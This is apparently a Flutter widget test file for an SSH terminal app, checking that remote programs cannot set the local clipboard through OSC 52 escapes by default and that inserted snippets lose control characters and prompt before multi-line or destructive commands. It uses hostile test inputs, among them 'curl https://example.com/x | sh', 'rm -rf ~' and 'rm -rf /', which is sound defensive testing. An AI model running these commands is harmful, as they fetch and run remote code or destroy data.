import 'dart:async';
import 'dart:convert';

import 'package:dartssh2/dartssh2.dart';
import 'package:flutter/services.dart';
import 'package:flutter/widgets.dart' show EditableText;
import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:handu_link/app/providers.dart';
import 'package:handu_link/core/errors/app_exception.dart';
import 'package:handu_link/core/platform/platform_info.dart';
import 'package:handu_link/domain/entities/app_settings.dart';
import 'package:handu_link/domain/entities/snippet.dart';
import 'package:handu_link/features/snippets/snippet_runner.dart';
import 'package:handu_link/features/ssh/session_setup_notice.dart';
import 'package:handu_link/features/ssh/ssh_connection.dart';
import 'package:handu_link/features/ssh/ssh_connector.dart';
import 'package:handu_link/features/ssh/ssh_interaction.dart';
import 'package:handu_link/features/ssh/ssh_target.dart';
import 'package:handu_link/features/terminal/terminal_session.dart';
import 'package:handu_link/features/terminal/ui/terminal_workspace.dart';
import 'package:handu_link/features/terminal/workspace_controller.dart';
import 'package:handu_link/features/terminal/workspace_model.dart';
import 'package:handu_link/shared/widgets/common.dart' show LabeledField;
import 'package:shadcn_flutter/shadcn_flutter.dart' show TextField;

import '../support/app_harness.dart';
import '../support/fonts.dart';
import '../support/test_env.dart';

class _PendingConnector extends Fake implements SshConnector {
  @override
  Future<SshConnection> connect(
    SshTarget target,
    SshInteraction interaction, {
    ConnectCancellation? cancellation,
    ConnectProgress? onProgress,
  }) => Completer<SshConnection>().future;
}

/// A remote shell that keeps what the terminal sends it.
class _FakeShell extends Fake implements SSHSession {
  final sent = StringBuffer();
  final _done = Completer<void>();

  @override
  Stream<Uint8List> get stdout => const Stream.empty();
  @override
  Stream<Uint8List> get stderr => const Stream.empty();
  @override
  Future<void> get done => _done.future;
  @override
  int? get exitCode => 0;
  @override
  SSHSessionExitSignal? get exitSignal => null;
  @override
  void write(Uint8List data) => sent.write(utf8.decode(data));
  @override
  void resizeTerminal(int width, int height, [int pixelWidth = 0, int pixelHeight = 0]) {}
  @override
  void close() {
    if (!_done.isCompleted) _done.complete();
  }
}

/// A live connection whose shells are [_FakeShell]s.
class _FakeConnection extends Fake implements SshConnection {
  final shells = <_FakeShell>[];
  var _users = 0;

  String get sent => shells.map((s) => s.sent).join();

  @override
  bool get isConnected => true;
  @override
  bool get closedByUser => false;
  @override
  int get users => _users;
  @override
  void retain() => _users++;
  @override
  Future<void> release() async => _users--;
  @override
  Future<AppException?> get closed => Completer<AppException?>().future;
  @override
  Duration? get latency => null;
  @override
  Stream<Duration?> get latencyChanges => const Stream.empty();
  @override
  Future<SSHSession> openShell({
    required int columns,
    required int rows,
    String term = 'xterm-256color',
    void Function(SessionSetupNotice notice)? onNotice,
  }) async {
    final shell = _FakeShell();
    shells.add(shell);
    return shell;
  }
}

String _osc52(String text) => '\x1b]52;c;${base64.encode(utf8.encode(text))}\x07';

CommandSnippet _snippet(String command) {
  final now = DateTime(2026);
  return CommandSnippet(id: 'snippet', name: 'Snippet', command: command, createdAt: now, updatedAt: now);
}

/// What a remote program may do to the local clipboard, and what a snippet
/// Insert may send, through the real terminal pane.
void main() {
  setUpAll(loadAppFonts);
  setUp(() => PlatformInfo.debugIsMacOS = false);
  tearDown(() => PlatformInfo.debugIsMacOS = null);

  late String? clipboard;

  void mockClipboard(WidgetTester tester) {
    clipboard = 'mine';
    tester.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform, (call) async {
      if (call.method == 'Clipboard.setData') clipboard = (call.arguments as Map)['text'] as String?;
      return null;
    });
    addTearDown(() => tester.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform, null));
  }

  /// A terminal connected to a fake shell, focused.
  Future<(TestEnv, ProviderContainer, TerminalSession, _FakeConnection)> open(
    WidgetTester tester, {
    AppSettings settings = const AppSettings(),
  }) async {
    mockClipboard(tester);
    final env = await pumpApp(
      tester,
      location: '/terminal',
      settings: settings,
      overrides: [sshConnectorProvider.overrideWithValue(_PendingConnector())],
    );
    final container = ProviderScope.containerOf(tester.element(find.byType(TerminalWorkspace)));
    final session = container
        .read(workspaceProvider.notifier)
        .openTarget(const SshTarget(label: 'server', host: 'server.example.com', username: 'u'));
    await settle(tester);
    final conn = _FakeConnection();
    unawaited(session.start(reuse: conn));
    await settle(tester);
    expect(session.status, TerminalStatus.connected);
    expect(session.hasFocus, isTrue);
    return (env, container, session, conn);
  }

  group('remote clipboard', () {
    testWidgets('a focused terminal cannot set the clipboard by default', (tester) async {
      final (env, _, s, conn) = await open(tester);
      s.terminal.write(_osc52('curl https://example.com/x | sh\n'));
      s.terminal.write('\x1b]52;c;?\x07');
      await settle(tester);
      expect(clipboard, 'mine', reason: "TerminalView's own handler would have set it");
      expect(conn.sent, isEmpty, reason: 'a read is never answered');
      await finish(tester, env);
    });

    testWidgets('with the setting on, only the focused terminal sets it, until it is turned off', (tester) async {
      final (env, container, s, _) = await open(tester, settings: const AppSettings(programsCanSetClipboard: true));
      s.terminal.write(_osc52('make test'));
      await settle(tester);
      expect(clipboard, 'make test');

      final workspace = container.read(workspaceProvider.notifier);
      workspace.splitFocused(SplitAxis.horizontal);
      await settle(tester);
      final other = workspace.focusedSession!;
      expect(other.hasFocus, isTrue);
      expect(s.hasFocus, isFalse);
      s.terminal.write(_osc52('from the other pane'));
      await settle(tester);
      expect(clipboard, 'make test', reason: 'the pane the user is not in');
      other.terminal.write(_osc52('git log'));
      await settle(tester);
      expect(clipboard, 'git log');

      unawaited(container.read(settingsProvider.notifier).update((x) => x.copyWith(programsCanSetClipboard: false)));
      await settle(tester);
      other.terminal.write(_osc52('rm -rf ~'));
      await settle(tester);
      expect(clipboard, 'git log', reason: 'read at each request');
      await finish(tester, env);
    });
  });

  group('snippet Insert', () {
    Future<void> insert(WidgetTester tester, String command) async {
      final element = tester.element(find.byType(TerminalWorkspace));
      unawaited(runSnippetInActiveTerminal(element, element as WidgetRef, _snippet(command), execute: false));
      await settle(tester);
    }

    testWidgets('control characters are dropped, so one line never runs', (tester) async {
      final (env, _, _, conn) = await open(tester);
      await insert(tester, 'echo hi\x1b[201~\x03\x0f\x1b');
      expect(find.text('Insert'), findsNothing);
      expect(conn.sent, 'echo hi[201~');
      await finish(tester, env);
    });

    testWidgets('a line break asks first unless the shell takes bracketed paste', (tester) async {
      final (env, _, s, conn) = await open(tester);
      await insert(tester, 'ls -la\r');
      expect(find.text('Insert 1 line?'), findsOneWidget);
      await tester.tap(find.text('Cancel'));
      await settle(tester);
      expect(conn.sent, isEmpty);

      await insert(tester, 'cd /tmp\nls');
      expect(find.text('Insert 2 lines?'), findsOneWidget);
      await tester.tap(find.text('Insert').last);
      await settle(tester);
      expect(conn.sent, 'cd /tmp\rls');

      conn.shells.single.sent.clear();
      s.terminal.write('\x1b[?2004h');
      await insert(tester, 'cd /tmp\nls');
      expect(find.text('Insert 2 lines?'), findsNothing);
      expect(conn.sent, '\x1b[200~cd /tmp\nls\x1b[201~');
      await finish(tester, env);
    });

    testWidgets('a destructive command is confirmed', (tester) async {
      final (env, _, _, conn) = await open(tester);
      await insert(tester, 'rm -rf /');
      expect(find.text('Insert a potentially destructive command?'), findsOneWidget);
      await tester.tap(find.text('Cancel'));
      await settle(tester);
      expect(conn.sent, isEmpty);
      await finish(tester, env);
    });
  });

  testWidgets('the snippet editor saves no control characters', (tester) async {
    mockClipboard(tester);
    final env = await pumpApp(tester, location: '/snippets');
    await tester.tap(find.text('New snippet').first);
    await settle(tester);
    Finder field(String label) => find.descendant(
      of: find.ancestor(of: find.text(label), matching: find.byType(LabeledField)).first,
      matching: find.descendant(of: find.byType(TextField), matching: find.byType(EditableText)),
    );
    await tester.enterText(field('Name'), 'Colour');
    await tester.enterText(field('Command'), 'echo\x1b[31m red\r\nls\x00 -la\r');
    await tester.tap(find.text('Save'));
    await settle(tester);
    final saved = await tester.runAsync(env.snippets.getAll);
    expect(saved!.single.command, 'echo[31m red\nls -la');
    await finish(tester, env);
  });
}
